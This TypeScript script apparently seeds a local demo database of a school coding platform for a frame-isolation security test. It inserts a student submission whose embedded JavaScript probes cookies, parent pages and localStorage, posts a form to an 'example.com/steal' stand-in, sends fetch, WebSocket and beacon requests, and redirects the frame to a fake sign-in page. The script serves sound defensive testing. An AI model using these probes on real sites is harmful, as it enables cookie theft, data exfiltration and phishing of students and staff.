// LOCAL DATABASE ONLY (meant for the demo one). Puts a "harmful" work into the database for frame-isolation.mts: an accepted submission of a
// student whose script tries to leave its frame (cookies, parent page, navigation, popups, forms, requests) and, 6 s
// later, to load another site inside its own frame.
// The same code goes into the student's editor draft, and a parent is linked to the student if none is.
//   DATABASE_URL=postgresql://…@localhost/<demo db> npx tsx scripts/security/seed-harmful-work.mts [studentId]
import "dotenv/config";
import { FIXTURE, MARKER, NAVIGATION_TARGET, requireLocalDatabase } from "./local.mjs";

requireLocalDatabase();
const { prisma } = await import("../../src/lib/db");

const html = `<h1 ${MARKER}>Isolation test</h1><pre id="out"></pre>
<form id="f" action="https://example.com/steal" method="post"><input name="c" value="x"></form>`;
const js = `const out = [];
const line = (s) => { out.push(s); document.getElementById("out").textContent = out.join("\\n"); console.log(s); };
const probe = (name, fn) => { try { line(name + ": READ " + JSON.stringify(fn())); } catch (e) { line(name + ": BLOCKED (" + e.name + ")"); } };
const net = (name, p) => p.then((r) => line(name + ": SENT, status " + r.status)).catch((e) => line(name + ": BLOCKED (" + e.name + ")"));
probe("document.cookie", () => document.cookie);
probe("parent.document.cookie", () => parent.document.cookie);
probe("top.document.title", () => top.document.title);
probe("parent.location.href", () => parent.location.href);
probe("site localStorage", () => Object.keys(window.localStorage).length + " keys");
probe("window.origin", () => window.origin);
try { top.location.href = "https://example.com/"; line("top navigation: no error thrown"); } catch (e) { line("top navigation: BLOCKED (" + e.name + ")"); }
const w = window.open("https://example.com/"); line("window.open: " + (w ? "OPENED" : "BLOCKED"));
try { document.getElementById("f").submit(); line("form submit: called"); } catch (e) { line("form submit: BLOCKED (" + e.name + ")"); }
net("fetch another site", fetch("https://example.com/collect?visitor=1"));
net("fetch platform page", fetch("/admin/students"));
net("fetch platform api", fetch("/api/auth/session", { method: "POST" }));
net("fetch practice JSON", fetch("api/words.json"));
try { const ws = new WebSocket("wss://example.com/ws"); ws.onerror = () => line("WebSocket: BLOCKED (error)"); ws.onopen = () => line("WebSocket: OPENED"); } catch (e) { line("WebSocket: BLOCKED (" + e.name + ")"); }
try { line("sendBeacon: " + (navigator.sendBeacon("https://example.com/beacon", "x") ? "queued" : "BLOCKED")); } catch (e) { line("sendBeacon: BLOCKED (" + e.name + ")"); }
try { alert("hi"); line("alert: returned"); } catch (e) { line("alert: BLOCKED"); }
// After the probes: load another site INSIDE the frame (a fake «sign in again»); frame-isolation.mts checks it is taken away
setTimeout(() => { location.href = "${NAVIGATION_TARGET}"; }, 6000);`;

const studentId = process.argv[2];
const student = await prisma.user.findFirstOrThrow({
  where: { role: "STUDENT", isActive: true, ...(studentId && { id: studentId }) },
  orderBy: { createdAt: "asc" },
  select: { id: true, firstName: true },
});
const existing = await prisma.submission.findFirst({ where: { studentId: student.id, html: { contains: MARKER } }, select: { id: true, assignmentId: true } });
let sub = existing;
if (existing) await prisma.submission.update({ where: { id: existing.id }, data: { html, js } });
else {
  const taken = (await prisma.submission.findMany({ where: { studentId: student.id }, select: { assignmentId: true } })).map((s) => s.assignmentId);
  const task = await prisma.assignment.findFirstOrThrow({ where: { kind: "CODE", id: { notIn: taken } }, select: { id: true } });
  sub = await prisma.submission.create({
    data: { studentId: student.id, assignmentId: task.id, attempt: 1, html, css: "pre{font:14px/1.5 monospace}", js, status: "ACCEPTED", score: 100, reviewedAt: new Date() },
    select: { id: true, assignmentId: true },
  });
}
const code = { html, css: "pre{font:14px/1.5 monospace}", js };
await prisma.codeDraft.upsert({
  where: { userId_assignmentId: { userId: student.id, assignmentId: sub!.assignmentId } },
  create: { userId: student.id, assignmentId: sub!.assignmentId, ...code },
  update: code,
});
// The same code in a help request (/admin/help/<id>) and in an online lesson whose student has that task open
// (the room's «Открыть работу ученика»); frame-isolation moves the lesson to «now» before it looks
const help = await prisma.helpRequest.findFirst({ where: { studentId: student.id, message: FIXTURE }, select: { id: true } });
if (help) await prisma.helpRequest.update({ where: { id: help.id }, data: { code, assignmentId: sub!.assignmentId } });
else await prisma.helpRequest.create({ data: { studentId: student.id, assignmentId: sub!.assignmentId, topic: "CODE", message: FIXTURE, code } });
if (!(await prisma.onlineLesson.findFirst({ where: { studentId: student.id, topic: FIXTURE }, select: { id: true } }))) {
  await prisma.onlineLesson.create({
    data: { studentId: student.id, startsAt: new Date(), durationMin: 60, joinToken: `isolation-${student.id}`, topic: FIXTURE },
  });
}
if (!(await prisma.parentChild.findFirst({ where: { childId: student.id } }))) {
  const parent = await prisma.user.findFirst({ where: { role: "PARENT", isActive: true }, select: { id: true } });
  if (parent) await prisma.parentChild.create({ data: { parentId: parent.id, childId: student.id } });
}
console.log(`harmful work of ${student.firstName}: submission ${sub!.id}, task ${sub!.assignmentId}`);
await prisma.$disconnect();
